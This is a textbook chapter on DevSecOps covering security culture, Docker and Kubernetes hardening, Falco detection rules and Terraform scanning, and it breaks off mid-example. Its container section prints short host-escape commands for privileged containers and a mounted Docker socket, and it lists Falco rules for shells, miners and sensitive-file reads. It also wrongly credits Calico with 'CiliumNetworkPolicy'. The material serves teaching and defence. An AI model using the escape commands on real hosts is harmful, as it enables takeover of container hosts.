# Chapter 18: DevSecOps — Security as Code

DevOps was a revolution in how teams ship software. DevSecOps is the evolution that makes that revolution safe. The average time to identify a breach is **204 days**. The average time to contain it is **73 more days** (IBM 2024). That's 277 days — nearly a year — of attacker dwell time in environments that never had security embedded in their development pipelines. DevSecOps cuts both numbers by embedding security at every step of the software delivery process, so vulnerabilities are caught in minutes during development rather than discovered by attackers months after production deployment. This chapter covers the complete DevSecOps toolkit: container security, Kubernetes hardening, CI/CD pipeline security, supply chain integrity, cloud posture management, and runtime threat detection.

---

## 1. DevSecOps Philosophy

### DevOps Culture: The Foundation

DevOps emerged from the fundamental tension between development teams (who want to ship new features fast) and operations teams (who want stable, reliable systems). Traditional organizations had these as separate teams with competing incentives, resulting in slow releases, blame-shifting, and poor collaboration.

DevOps resolved this through three principles (from Gene Kim's "The Phoenix Project" and "The DevOps Handbook"), called "The Three Ways":

**The First Way: Flow (Systems Thinking)**
Optimize the entire value stream from development to production, not individual silos. Fast, smooth work flowing left to right. Practices: CI/CD, automated testing, deployment automation, infrastructure as code.

**The Second Way: Feedback**
Fast feedback loops from right (production) to left (development). Operations problems feed back to development to improve. Practices: monitoring, alerting, incident postmortems, feature flags.

**The Third Way: Continuous Learning and Experimentation**
Create a culture of high-trust experimentation. Safe to fail, fail fast, learn fast. Practices: blameless postmortems, game days, chaos engineering.

### Adding Security to the Three Ways

**Security in Flow**: Security checks that don't break flow. This means: automated, fast, integrated into existing workflows. NOT: manual security reviews that take weeks. If a security gate takes 30 minutes, developers work around it. If it takes 30 seconds, they trust it.

**Security in Feedback**: Security feedback in minutes, not months. When a developer commits code with a SQL injection, they should know within minutes — not discover it in a penetration test six months later. Pre-commit hooks, PR scanning, IDE plugins.

**Security in Continuous Learning**: Blameless security postmortems. When a breach occurs, don't ask "who did this" — ask "what in our SYSTEM allowed this to happen?" Learning from incidents to improve the system.

### The "Security Team Says No" Anti-Pattern

The traditional security model in many enterprises:

```
Development builds feature
          |
          v
    [SECURITY REVIEW]
          |
    Security says NO
          |
          v
  Goes back to development
    (weeks lost)
          |
          v
    Re-review cycle
    (more weeks lost)
```

Why this fails:
- Security team becomes a bottleneck and a blocker
- Adversarial relationship: Security as "The Department of No"
- Security reviews happen too late to be cost-effective (code already written)
- Doesn't scale: 1 security person per 100 developers is unsustainable
- No security knowledge transferred to development teams
- Security is seen as external, developers don't feel responsible for it

The DevSecOps model inverts this:

```
Security team provides:
  - Automated tools embedded in CI/CD
  - Training and education programs
  - Security libraries and patterns
  - Consultation (not gatekeeping)
  - Guardrails that enable rather than block

Development teams:
  - Own security of their services
  - Run security tools themselves
  - Fix issues surfaced by automated scanning
  - Consult security team for complex questions
```

### Security Champions Program

A Security Champion is a developer (not a security specialist) who takes on a security awareness role within their team. They are the bridge between the central security team and the development team.

What Security Champions do:
- Attend security training (more than regular developers)
- Triage SAST/DAST results for their team (reducing security team bottleneck)
- Review security implications of architectural decisions
- Evangelize security practices within their team
- Escalate complex security questions to the central security team
- Review security-sensitive pull requests

Why it works:
- Scales security expertise: 1 champion per team vs 1 security person per organization
- Peer influence: developers listen to other developers better than security auditors
- Context: champion understands their team's codebase and can triage findings intelligently
- Career development: developers get security skills, companies get security culture

Typical time commitment: 10-20% of work time. Compensation: dedicated training budget, conference attendance, career recognition.

```
DevSecOps Feedback Loops:
==========================

              [SECURITY TEAM]
              (Enablers, not gatekeepers)
                     |
        [Tools] [Training] [Standards] [Libraries]
                     |
DEV                BUILD                  PROD
 |                   |                      |
[Code]--[Pre-commit]-[CI Pipeline]--[CD]--[Monitor]
  |          |            |           |        |
IDE      Secrets       SAST         IaC    Runtime
Lint      Scan         SCA         Scan   Detection
Plugins   Hooks        DAST               SIEM
           |            |                    |
           |<--[Fast Feedback: minutes]------>|
           |                                  |
           Security champions triage results  |
           Security team consults on complex  |
           issues, builds better tools        |

Goal: Developers find and fix security issues themselves.
Security team: build the pipeline, not block the people.
```

### Blameless Postmortems for Security Incidents

When a security incident occurs, the worst response is finding someone to blame. Why? Because:
- People make security mistakes not because they're careless, but because systems made the insecure path easier than the secure path
- Blame culture drives incidents underground — people hide mistakes rather than report them
- Blame doesn't fix the systemic issues that allowed the incident to happen

The blameless postmortem approach:
- Focus on the SYSTEM, not the individual
- "What in our process, tooling, or training allowed this to happen?"
- "How do we make this impossible to happen again?"
- Action items target systems, processes, and tools

Blameless postmortem template:
```
SECURITY INCIDENT POSTMORTEM
Date: [date]
Incident: [description]
Severity: [Critical/High/Medium/Low]
Duration: [detection time + containment time]

TIMELINE:
[Time]: [What happened]

CONTRIBUTING FACTORS (NOT blame):
- System/process/tooling issues that allowed this

WHAT WENT WELL:
- Detection was fast because of X
- Response was coordinated via Y

WHAT COULD BE IMPROVED:
- [Specific improvement with owner and date]

ACTION ITEMS:
- [Action] | [Owner] | [Due Date]
- [Action] | [Owner] | [Due Date]
```

### Security Metrics in DevSecOps

Track metrics that drive behavior change, not just compliance:

**Mean Time to Detect (MTTD)**: How long from vulnerability introduction to detection? (Goal: minutes for code-level issues, hours for runtime)

**Mean Time to Respond (MTTR)**: How long from detection to remediation? (Goal: Critical = 24h, High = 7 days)

**Vulnerability Age**: How old are open vulnerabilities on average? Aging vulnerabilities mean SLAs aren't being enforced.

**Escape Rate**: What percentage of vulnerabilities make it to production without being caught in the pipeline? (Goal: <5% for critical, <10% for high)

**Deployment Frequency**: Are security checks slowing down deployments? (DevSecOps shouldn't reduce this)

**Security Debt**: Total number of open vulnerabilities × severity weighting. Should trend downward over time.

**Coverage**: What percentage of services have security scanning configured? (Goal: 100%)

---

## 2. Secure Container Security

### Docker Architecture and Isolation Mechanisms

Containers are not virtual machines. VMs have their own kernel, their own OS, and hardware virtualization (CPU rings, memory separation). Containers SHARE the host kernel — they're isolated processes using Linux kernel features.

**Namespaces** — isolation of what processes can see:
- `pid namespace`: container can't see processes outside its namespace
- `net namespace`: container has its own network stack, IP, interfaces
- `mnt namespace`: container has its own filesystem view (union mount)
- `user namespace`: container's UID 0 (root) maps to unprivileged host UID
- `uts namespace`: container has its own hostname
- `ipc namespace`: isolated IPC (shared memory, semaphores)

**cgroups** — resource limits:
- Limits CPU, memory, disk I/O, network bandwidth
- Prevents one container from starving others
- `docker run --memory=512m --cpus=0.5 myapp`

**Capabilities** — fine-grained root permissions:
- Traditional Unix: root (UID 0) has ALL power, non-root has almost none
- Linux capabilities split root power into 38 individual capabilities
- `CAP_NET_BIND_SERVICE`: bind ports below 1024 (needed to run nginx on port 80)
- `CAP_SYS_ADMIN`: massive privilege — avoid this
- `CAP_CHOWN`: change file ownership
- Docker default: runs with reduced capabilities, but still too many

**Security implication**: Container isolation is GOOD but NOT as strong as VM isolation. A kernel vulnerability can affect ALL containers on a host. This is why defense-in-depth matters even within containers.

### Container Security Layers

```
Container Security Layers:
===========================

+------------------------------------------+
|    APPLICATION CODE                       | <- Secure coding, input validation
+------------------------------------------+
|    APPLICATION DEPENDENCIES               | <- SCA scanning, vulnerability mgmt
+------------------------------------------+
|    BASE IMAGE (OS libraries, glibc, etc) | <- Minimal base, regular patching
+------------------------------------------+
|    CONTAINER RUNTIME (containerd/runc)   | <- Seccomp, AppArmor, capabilities
+------------------------------------------+
|    CONTAINER ENGINE (Docker/podman)      | <- Rootless mode, no socket exposure
+------------------------------------------+
|    HOST OS KERNEL                         | <- Kernel updates, gVisor isolation
+------------------------------------------+
|    HARDWARE / HYPERVISOR                  | <- VM-level isolation for untrusted
+------------------------------------------+

Attack path to container escape:
  App vuln -> RCE in container -> Escape via misconfig -> Host root
  
Defend each layer independently:
  - App: secure coding
  - Dependencies: SCA
  - Image: minimal, patched
  - Runtime: seccomp profile, AppArmor, drop capabilities
  - Engine: non-root, no privileged
  - Kernel: patched, gVisor for extra isolation
  - Hardware: separate nodes for untrusted workloads
```

### Dockerfile Security Best Practices

The Dockerfile defines everything about your container's security posture. A secure Dockerfile is as important as secure application code.

```dockerfile
# =============================================================
# BAD DOCKERFILE (common mistakes):
# =============================================================
FROM ubuntu:latest          # Unpinned version, large attack surface
                             # 'latest' tag can change unexpectedly

RUN apt-get update && \
    apt-get install -y \
    git curl wget build-essential python3-dev  # Dev tools in PRODUCTION!

COPY . /app                  # Copies everything including .env, .git, secrets!

ENV DB_PASSWORD=secret123    # SECRET IN IMAGE LAYER - permanent, extractable
ENV AWS_SECRET_KEY=abc123def # Anyone with docker pull can read this!

WORKDIR /app

# Running as root (UID 0) - if exploited, attacker is root in container
CMD ["python", "app.py"]


# =============================================================
# SECURE DOCKERFILE (multi-stage, hardened):
# =============================================================

# Stage 1: Build environment (dev tools stay here, never go to prod)
FROM python:3.11-slim AS builder
WORKDIR /build

# Pin to specific version for reproducibility
COPY requirements.txt .
RUN pip install --no-cache-dir --user -r requirements.txt

# Stage 2: Production image (minimal, hardened)
FROM python:3.11-slim AS production

# Create non-root user BEFORE anything else
# UID/GID 1000 is a common convention for first non-root user
RUN groupadd -r -g 1000 appuser && \
    useradd -r -u 1000 -g appuser -s /sbin/nologin -c "App user" appuser

# Install only production dependencies, no build tools
# Update packages for latest security patches
RUN apt-get update && \
    apt-get upgrade -y && \
    apt-get install -y --no-install-recommends \
        ca-certificates && \  # Only what's absolutely necessary
    rm -rf /var/lib/apt/lists/*  # Clean up apt cache (reduces image size)

WORKDIR /app

# Copy Python packages from build stage
COPY --from=builder --chown=appuser:appuser \
     /root/.local /home/appuser/.local

# Copy only application source, explicitly
COPY --chown=appuser:appuser ./src /app/src

# Switch to non-root user
USER appuser

# Expose non-privileged port (>1024, doesn't need CAP_NET_BIND_SERVICE)
EXPOSE 8080

# Healthcheck for orchestrator
HEALTHCHECK --interval=30s --timeout=5s --start-period=5s --retries=3 \
    CMD curl -f http://localhost:8080/health || exit 1

# No secrets in CMD or ENTRYPOINT - inject at runtime via env or vault
CMD ["python", "-m", "uvicorn", "src.main:app", \
     "--host", "0.0.0.0", "--port", "8080", \
     "--no-access-log"]  # Don't log to stdout (use structured logging)
```

**Docker run security hardening flags:**
```bash
docker run \
  --read-only \                          # Read-only root filesystem
  --tmpfs /tmp:size=128m,noexec,nosuid \ # Writable /tmp in memory, noexec!
  --tmpfs /app/cache:size=256m \         # Writable cache dir
  --user 1000:1000 \                     # Force non-root even if Dockerfile forgot
  --cap-drop ALL \                       # Drop ALL capabilities first
  --cap-add NET_BIND_SERVICE \           # Then add ONLY what's needed
  --security-opt no-new-privileges \     # Prevent privilege escalation
  --security-opt seccomp=/etc/seccomp/myapp.json \  # Custom syscall filter
  --memory 512m \                        # Memory limit
  --memory-swap 512m \                   # No swap (swap = memory pressure leak)
  --cpus 0.5 \                          # CPU limit
  --pids-limit 100 \                    # Limit number of processes (fork bomb protection)
  --network my-isolated-network \       # Not default bridge (which allows DNS discovery)
  myapp:1.2.3                           # Specific version tag, never :latest in prod
```

### Container Image Scanning

Before any container runs in production, scan it for known vulnerabilities in OS packages and application libraries.

```bash
# Trivy - most comprehensive, all-in-one:
# Scan image for OS + library vulnerabilities:
trivy image myapp:latest

# Critical/High only, fail CI if found:
trivy image --severity CRITICAL,HIGH --exit-code 1 myapp:latest

# SARIF output for GitHub Security tab:
trivy image --format sarif --output trivy-results.sarif myapp:latest

# Scan filesystem (for source code scanning, not image):
trivy fs ./

# Scan with SBOM generation:
trivy image --format cyclonedx --output sbom.json myapp:latest

# Grype (Anchore) - fast, good database coverage:
grype myapp:latest
grype myapp:latest --fail-on high
grype myapp:latest --add-cpes-if-none  # Better detection via CPE matching

# Docker Scout (built into Docker CLI):
docker scout cves myapp:latest
docker scout recommendations myapp:latest  # Suggests base image updates
docker scout compare myapp:1.2.2 myapp:1.2.3  # Compare versions

# Snyk Container:
snyk container test myapp:latest
snyk container monitor myapp:latest  # Continuous monitoring
```

**Image scanning in CI/CD pipeline:**
```yaml
# GitHub Actions example:
- name: Build Image
  run: docker build -t myapp:${{ github.sha }} .

- name: Trivy Container Scan
  uses: aquasecurity/trivy-action@master
  with:
    image-ref: myapp:${{ github.sha }}
    format: 'table'
    exit-code: '1'           # FAIL build on critical/high findings
    ignore-unfixed: true     # Only report fixable vulns (there's a patch)
    severity: 'CRITICAL,HIGH'
    
- name: Push to registry only if scan passed
  if: success()              # Only push if previous step (scan) passed!
  run: docker push myapp:${{ github.sha }}
```

### Container Escape Vulnerabilities

Container escapes break out of the isolation boundary and gain access to the host system. This is the most severe class of container vulnerability.

**CVE-2019-5736 (runc container escape) — HIGH severity:**

runc is the OCI container runtime used by Docker, containerd, Kubernetes, and most container systems.

Vulnerability: an attacker inside a container could overwrite the runc binary on the host filesystem. The next time Docker/Kubernetes spawned a new container, the malicious runc would execute as root on the host.

Conditions: attacker needs to either (1) start as root in the container (UID 0) and the host kernel is vulnerable, or (2) have an admin exec into their container.

Impact: complete host takeover — root on the container host means root on every other container on that host.

Fix: runc v1.0-rc6+. This CVE accelerated adoption of user namespaces (map container root to unprivileged host user) and rootless containers.

Lesson: Even the container runtime itself can have critical vulnerabilities. Defense-in-depth (gVisor, VM isolation for untrusted workloads) matters.

**Privileged Container Escape:**
```bash
# If a container is run with --privileged:
# Inside container:
ls /dev/  # All host devices visible!
mkdir /tmp/hostfs
mount /dev/sda1 /tmp/hostfs  # Mount host root filesystem
chroot /tmp/hostfs /bin/bash  # Become host root
# You're now on the HOST system with full access to:
# - All other containers' filesystems
# - Host SSH keys, credentials
# - Cloud metadata service (AWS IMDS: 169.254.169.254)
# - Kubernetes API tokens
```

Never use `--privileged` in production. Not even "temporarily." Not even for debugging. Use specific capability additions (`--cap-add`) for what you actually need.

**Docker Socket Mount — The Most Common Escape Vector:**
```bash
# If /var/run/docker.sock is mounted inside a container:
# (Common in CI/CD agents, monitoring tools)
# Inside container with access to docker.sock:
docker run -v /:/hostfs --privileged -it alpine:latest chroot /hostfs
# This just spawned a PRIVILEGED container with the HOST filesystem mounted.
# You have full host root access.
# Your "contained" CI agent just escaped to the host.
```

Defense: Never mount docker.sock in containers. Use rootless Docker or Podman (no socket needed). For CI/CD that needs to build images: use kaniko (builds Docker images without Docker daemon), Buildah, or img.

**gVisor (Google's Container Sandbox):**
gVisor adds an extra isolation layer between containers and the host kernel. It implements a subset of the Linux system call interface in user space, in Go. Container processes make syscalls to gVisor's "Sentry" (not the host kernel directly). gVisor then makes limited syscalls to the host kernel.

Benefits:
- Container kernel exploits don't reach the host kernel
- Dramatically reduces attack surface
- Used in Google Cloud Run, GKE Sandbox, Firebase

Tradeoffs:
- 10-30% performance overhead for syscall-heavy workloads
- Not 100% Linux API compatible (some applications need specific kernel features)
- Compatible with OCI runtime interface (mostly drop-in)

---

## 3. Kubernetes Security

### The Kubernetes Threat Model

Kubernetes is incredibly powerful — and that power creates a large attack surface. Understanding the threat model is essential to securing it.

**Kubernetes Architecture (brief):**
- **API Server**: the brain — all components communicate through it, REST API
- **etcd**: key-value store — contains ALL cluster state, ALL secrets, ALL configs
- **kubelet**: agent running on each node, executes pods
- **kube-proxy**: manages network routing for services
- **Controller Manager**: watches state, reconciles (deployment scaling, etc.)
- **Scheduler**: assigns pods to nodes

**The attack path a compromised pod can take:**

```
Kubernetes Attack Paths from Compromised Pod to Cluster Admin:
==============================================================

[INTERNET] --> [Ingress/LoadBalancer] --> [Pod: Web Application]
                                                    |
                                        [COMPROMISED via RCE]
                                                    |
            +-------------------+------------------+-------------------+
            |                   |                  |                   |
[Default ServiceAccount]  [Other Pods via      [Privileged Pod      [Cloud Metadata
[Token Auto-mounted]       Network (no policy)] Escape to Node]     Service IMDS]
            |                   |                  |                   |
 [kubectl with token]   [Redis, DB, internal]  [Node root FS]    [Cloud IAM Role]
            |                   |                  |                   |
[List ALL Secrets]        [Lateral Movement]  [All pods on node]  [Cloud API access]
            |                                      |                   |
[ClusterAdmin Role?]                     [Steal secrets from      [S3, RDS, etc.]
 If yes: FULL CLUSTER                     other pod filesystems]
 COMPROMISE                                        |
            |                                      |
            +--------------------------------------+
                              |
                    [CLUSTER ADMIN achieved]
                              |
              +---------------+---------------+
              |               |               |
       [Deploy          [Exfiltrate      [Create new
        Backdoor        ALL secrets      admin users
        DaemonSet       from etcd]       for persistence]
        (runs on
         ALL nodes)]

Prevention at each step:
=========================
[Default SA Token]   --> automountServiceAccountToken: false
                         RBAC: no wildcard permissions
[Network lateral]    --> NetworkPolicy: default deny all
                         East-west traffic control
[Privileged Pod]     --> PodSecurity admission: restricted profile
                         OPA/Gatekeeper policies
[etcd access]        --> Encrypt secrets at rest (EncryptionConfig)
                         Firewall etcd (only API server can reach it)
[IMDS access]        --> IMDSv2 required (hop limit 1)
                         Workload identity (no node-level IAM role for pods)
[Cloud IAM]          --> Workload Identity (AWS IRSA, GKE Workload Identity)
                         Least-privilege IAM roles per service
```

### RBAC Deep Dive

Role-Based Access Control (RBAC) in Kubernetes controls what API calls each subject (user, service account) can make. Misconfigured RBAC is the most common Kubernetes security mistake.

**RBAC components:**
- **Subject**: who (User, ServiceAccount, Group)
- **Role/ClusterRole**: what (list of allowed API calls)
- **RoleBinding/ClusterRoleBinding**: grants a Role to a Subject

```yaml
# EXAMPLE: Least privilege RBAC for a specific microservice

# 1. Create a dedicated ServiceAccount for the service
apiVersion: v1
kind: ServiceAccount
metadata:
  name: payment-service
  namespace: production
  annotations:
    # AWS IRSA: link to specific IAM role (not node-level role)
    eks.amazonaws.com/role-arn: arn:aws:iam::123456789:role/payment-service-role
# CRITICAL: disable auto-mounting the default token
automountServiceAccountToken: false

---
# 2. Define what this service needs to do
# Can only READ ConfigMaps (for configuration) in its OWN namespace
apiVersion: rbac.authorization.k8s.io/v1
kind: Role
metadata:
  namespace: production
  name: payment-service-role
rules:
# Only what's absolutely needed:
- apiGroups: [""]
  resources: ["configmaps"]
  resourceNames: ["payment-service-config"]  # Only THIS specific configmap!
  verbs: ["get"]
- apiGroups: [""]
  resources: ["secrets"]
  resourceNames: ["payment-service-db-creds"]  # Only THIS specific secret!
  verbs: ["get"]
# NOT: resources: ["*"], NOT: verbs: ["*"]
# NOT: ClusterRole (cluster-wide) when namespace-scoped Role suffices

---
# 3. Bind the role to the service account
apiVersion: rbac.authorization.k8s.io/v1
kind: RoleBinding
metadata:
  name: payment-service-binding
  namespace: production
subjects:
- kind: ServiceAccount
  name: payment-service
  namespace: production
roleRef:
  kind: Role
  name: payment-service-role
  apiGroup: rbac.authorization.k8s.io
```

**Common RBAC misconfigurations:**

```yaml
# BAD: Wildcard permissions (anything = everything)
rules:
- apiGroups: ["*"]
  resources: ["*"]
  verbs: ["*"]
# This gives ClusterAdmin-equivalent power to the subject!

# BAD: ClusterRole when namespace Role suffices
# If payment-service only operates in 'production' namespace,
# use Role (namespaced) not ClusterRole (cluster-wide)

# BAD: ClusterRoleBinding to powerful ClusterRole
subjects:
- kind: ServiceAccount
  name: default  # The DEFAULT service account!
  namespace: production
roleRef:
  kind: ClusterRole
  name: cluster-admin  # Full admin on entire cluster!
```

**Audit RBAC permissions:**
```bash
# What can the default service account in namespace 'production' do?
kubectl auth can-i --list \
  --as=system:serviceaccount:production:default \
  -n production

# Can this SA create pods cluster-wide?
kubectl auth can-i create pods \
  --as=system:serviceaccount:production:payment-service \
  --all-namespaces

# Find all cluster-admin bindings (blast radius if compromised):
kubectl get clusterrolebindings -o json | \
  jq '.items[] | select(.roleRef.name=="cluster-admin") | .subjects'

# Tool: rbac-tool (cross-platform)
rbac-tool policy-rules -e payment-service -n production
rbac-tool who-can create pods
```

### Kubernetes Secrets: The etcd Problem

Kubernetes Secrets are... not very secret by default.

**The problem:**
```bash
# Default: secrets stored as base64 in etcd
# base64 is ENCODING, not ENCRYPTION

# Create a secret:
kubectl create secret generic db-password --from-literal=password=SuperSecret123

# What's actually stored in etcd:
etcdctl get /registry/secrets/default/db-password
# Output contains: cGFzc3dvcmQ6IFN1cGVyU2VjcmV0MTIz
# That's base64 for "password: SuperSecret123"

# If attacker reaches etcd: all secrets readable in seconds
```

**Solution 1: Encryption at rest with EncryptionConfiguration:**
```yaml
# /etc/kubernetes/encryption-config.yaml
# Apply via kube-apiserver --encryption-provider-config flag
apiVersion: apiserver.config.k8s.io/v1
kind: EncryptionConfiguration
resources:
  - resources: ["secrets"]
    providers:
    - aescbc:          # AES-CBC encryption
        keys:
        - name: key1
          secret: <base64-of-32-byte-random-key>
    - identity: {}    # Fallback: read existing unencrypted secrets during migration
```

After enabling: secrets in etcd are AES-CBC encrypted. Still need to protect the encryption key (store in HSM or cloud KMS).

**Solution 2: External Secrets (Recommended for production):**

Store secrets in HashiCorp Vault, AWS Secrets Manager, or Azure Key Vault. Use the External Secrets Operator to sync them into Kubernetes Secrets on demand.

```yaml
# ExternalSecret: pulls from AWS Secrets Manager, creates K8s Secret
apiVersion: external-secrets.io/v1beta1
kind: ExternalSecret
metadata:
  name: database-credentials
  namespace: production
spec:
  refreshInterval: 1h       # Re-sync every hour
  secretStoreRef:
    name: aws-secrets-manager
    kind: SecretStore
  target:
    name: db-creds          # Name of K8s Secret to create
  data:
  - secretKey: DB_PASSWORD
    remoteRef:
      key: prod/payment-service/database  # Path in Secrets Manager
      property: password
```

Benefits:
- Secret isn't in etcd at all (only the ExternalSecret CRD definition)
- Secret rotation in Vault/Secrets Manager automatically syncs to K8s
- Audit trail in Vault: who accessed the secret?
- Secret can be rotated without redeploying the application

### Network Policies: Default Deny Everything

By default, all pods in a Kubernetes cluster can communicate with each other — no network isolation. This means a compromised pod can reach every database, every internal API, every other pod.

```yaml
# Step 1: Default deny ALL ingress and egress in a namespace
# Apply this to EVERY namespace (except kube-system)
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: default-deny-all
  namespace: production
spec:
  podSelector: {}  # Matches ALL pods in namespace
  policyTypes:
  - Ingress
  - Egress
  # No ingress/egress rules = deny all by default

---
# Step 2: Allow only specific necessary traffic
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: allow-frontend-to-backend
  namespace: production
spec:
  podSelector:
    matchLabels:
      app: backend-api     # This policy applies to backend pods
  ingress:
  - from:
    - podSelector:
        matchLabels:
          app: frontend    # Only from frontend pods
    ports:
    - protocol: TCP
      port: 8080           # Only on port 8080

---
# Allow DNS resolution (required for service discovery)
apiVersion: networking.k8s.io/v1
kind: NetworkPolicy
metadata:
  name: allow-dns
  namespace: production
spec:
  podSelector: {}
  egress:
  - to:
    - namespaceSelector:
        matchLabels:
          kubernetes.io/metadata.name: kube-system
    ports:
    - port: 53
      protocol: UDP
    - port: 53
      protocol: TCP
```

**Network policy enforcement requires a CNI plugin that supports it:**
- Calico: most popular, supports both NetworkPolicy and its own CiliumNetworkPolicy
- Cilium: eBPF-based, L7 awareness (HTTP, gRPC), very powerful
- Weave: simpler, less features
- Flannel: does NOT support NetworkPolicy by itself

### Pod Security Standards

Pod Security Standards (PSS) replaced the deprecated PodSecurityPolicy (PSP) in Kubernetes 1.25. Three profiles:

**Privileged**: No restrictions. For system components (CNI plugins, monitoring DaemonSets).

**Baseline**: Prevents known privilege escalations. For most application workloads.
- No privileged containers
- No hostPID, hostIPC, hostNetwork
- No host path volumes (except specific safe ones)
- No dangerous capabilities (NET_RAW, etc.)

**Restricted**: Hardened, most secure. For sensitive/untrusted workloads.
- Everything in Baseline, plus:
- Must run as non-root
- Must drop ALL capabilities
- Must use seccomp: runtime/default or specific profile
- Must use allowPrivilegeEscalation: false
- Limited volume types

```yaml
# Enforce restricted profile on production namespace
apiVersion: v1
kind: Namespace
metadata:
  name: production
  labels:
    # enforce: fail pod creation if it doesn't meet standard
    pod-security.kubernetes.io/enforce: restricted
    # audit: log violations but allow
    pod-security.kubernetes.io/audit: restricted
    # warn: warn in admission response but allow
    pod-security.kubernetes.io/warn: restricted
    pod-security.kubernetes.io/enforce-version: latest
```

### OPA/Gatekeeper — Policy as Code

OPA (Open Policy Agent) with Gatekeeper provides a policy engine for Kubernetes. Policies written in Rego (a declarative policy language) are enforced as admission controller webhooks.

```yaml
# ConstraintTemplate: define a reusable policy type
apiVersion: templates.gatekeeper.sh/v1
kind: ConstraintTemplate
metadata:
  name: k8srequirenonroot
spec:
  crd:
    spec:
      names:
        kind: K8sRequireNonRoot
  targets:
  - target: admission.k8s.gatekeeper.sh
    rego: |
      package k8srequirenonroot
      
      violation[{"msg": msg}] {
        container := input.review.object.spec.containers[_]
        not container.securityContext.runAsNonRoot
        msg := sprintf("Container %v must run as non-root", [container.name])
      }
      
      violation[{"msg": msg}] {
        container := input.review.object.spec.containers[_]
        container.securityContext.runAsUser == 0
        msg := sprintf("Container %v cannot run as UID 0", [container.name])
      }

---
# Constraint: apply the policy
apiVersion: constraints.gatekeeper.sh/v1beta1
kind: K8sRequireNonRoot
metadata:
  name: require-non-root-all-namespaces
spec:
  match:
    kinds:
    - apiGroups: [""]
      kinds: ["Pod"]
    excludedNamespaces: ["kube-system"]  # Exclude system namespace
```

### Falco — Kubernetes Runtime Threat Detection

Falco is a cloud-native runtime security tool. It uses eBPF or kernel modules to intercept system calls and detect anomalous behavior patterns.

**How Falco works:**
- Runs as a DaemonSet (one pod per node)
- Uses eBPF to hook into kernel syscalls
- Evaluates each syscall against rules written in YAML
- Sends alerts to Slack, PagerDuty, Elasticsearch, Falco Sidekick

```yaml
# Falco rules (examples):

# Alert if a shell is spawned inside any container
# (Legitimate applications don't need shells in production)
- rule: Shell spawned in container
  desc: A shell was spawned in a container
  condition: >
    container.id != host and
    proc.name in (shell_binaries) and
    spawned_process and
    container_entrypoint and
    not user_shell_container_exclusions
  output: >
    Shell spawned in container (user=%user.name user_loginuid=%user.loginuid
    container_id=%container.id container_name=%container.name
    image=%container.image.repository:%container.image.tag
    shell=%proc.name parent=%proc.pname cmdline=%proc.cmdline)
  priority: WARNING
  tags: [container, shell, mitre_execution]

# Alert on cryptocurrency mining indicators
- rule: Detect crypto mining tools
  desc: Detect execution of known crypto mining tools
  condition: >
    spawned_process and
    (proc.name in (crypto_mining_binaries) or
     proc.cmdline contains "stratum+tcp://" or
     proc.cmdline contains "stratum+ssl://")
  output: >
    Crypto mining detected (user=%user.name command=%proc.cmdline
    container=%container.name image=%container.image.repository)
  priority: CRITICAL

# Alert on write to sensitive host paths
- rule: Write below host etc
  desc: An attempt to write to /etc on the host filesystem
  condition: >
    open_write and
    not container and
    fd.name startswith /etc
  output: >
    Write to /etc on host (user=%user.name command=%proc.cmdline
    file=%fd.name)
  priority: ERROR

# Alert on sensitive data access patterns (exfiltration indicator)
- rule: Read sensitive file untrusted
  desc: A process reads a file containing sensitive data
  condition: >
    open_read and
    sensitive_files and
    not proc_is_new_session_leader and
    not trusted_sensitive_file_callers
  output: >
    Sensitive file opened for reading (user=%user.name
    process=%proc.name file=%fd.name container=%container.name)
  priority: WARNING
```

```bash
# Install Falco with Helm (eBPF mode, no kernel module):
helm repo add falcosecurity https://falcosecurity.github.io/charts
helm install falco falcosecurity/falco \
  --namespace falco-system \
  --create-namespace \
  --set driver.kind=ebpf \
  --set falcosidekick.enabled=true \
  --set falcosidekick.config.slack.webhookurl="https://hooks.slack.com/..." \
  --set falcosidekick.config.pagerduty.routingKey="YOUR_PD_KEY"
```

---

## 4. Infrastructure as Code (IaC) Security

### Why IaC Security is Critical

Infrastructure as Code means your entire infrastructure — network topology, firewall rules, database configurations, IAM permissions — is defined in text files. This is powerful: it's version-controlled, repeatable, auditable. But it also means a single misconfigured file can open your entire environment.

Real-world IaC security failures:
- **CapitalOne 2019 breach ($80M fine)**: SSRF vulnerability + overprivileged EC2 IAM role = 100 million customer records exposed. The IAM role was likely defined in IaC with too-broad permissions.
- **Twitch 2021**: 125GB of internal data (source code, salaries, AWS keys) exposed. Internal S3 buckets and repositories not properly protected.
- **Thousands of exposed S3 buckets**: A Terraform module without explicit public access blocking creates a public bucket. Developers copy-paste the module. Sensitive data is exposed.

### Terraform Security Scanning

```bash
# Checkov: comprehensive IaC scanner (Bridgecrew/Palo Alto Networks)
pip install checkov
checkov -d ./terraform --framework terraform
checkov -d ./terraform --check CKV_AWS_18,CKV_AWS_19  # Specific checks
checkov -d ./terraform --output sarif > checkov.sarif  # SARIF for GitHub

# tfsec: fast Terraform-specific scanner (acquired by Aqua Security)
tfsec ./terraform --minimum-severity HIGH
tfsec ./terraform --format sarif > tfsec.sarif

# Terrascan: multi-framework (Terraform, K8s, Dockerfiles, CloudFormation, Helm)
terrascan scan -t terraform -d ./terraform
terrascan scan -t k8s -d ./k8s-manifests
```

**Common Terraform Security Misconfigurations:**

```hcl
# =======================================================
# BAD EXAMPLES with explanations:
# =======================================================

# 1. S3 bucket accessible from internet
resource "aws_s3_bucket" "sensitive_data" {
  bucket = "my-company-customer-data"
  acl    = "public-read"          # WRONG: public!
}
# Anyone on internet can list and download all objects

# FIXED:
resource "aws_s3_bucket_public_access_block" "sensitive_data" {
  bucket = aws_s3_bucket.sensitive_data.id
  block_public_acls       = true  # Block public ACLs
  block_public_policy     = true  # Block public bucket policies
  ignore_public_acls      = true  # Ignore existing public ACLs
  restrict_public_buckets = true  # Restrict public access
}

# 2. Security group allowing SSH from internet
resource "aws_security_group_rule" "ssh_open" {
  type        = "ingress"
  from_port   = 22
  to_port     = 22
  protocol    = "tcp"
  cidr_blocks = ["0.0.0.0/0"]    # WRONG: SSH from entire internet!
  # Bots scan port 22 within minutes of any new EC2 instance
}

# FIXED: SSH via bastion host or Systems Manager only
resource "aws_security_group_rule" "ssh_bastion" {
  type                     = "ingress"
  from_port                = 22
  to_port                  = 22
  protocol                 = "tcp"
  source_security_group_id = aws_security_group.bastion.id  # Only from bastion
}

# 3. IAM wildcard permissions
resource "aws_iam_policy" "overprivileged" {
  policy = jsonencode({
    Statement = [{
      Effect   = "Allow"
      Action   = "*"          # WRONG: ALL actions
      Resource = "*"          # WRONG: ALL resources
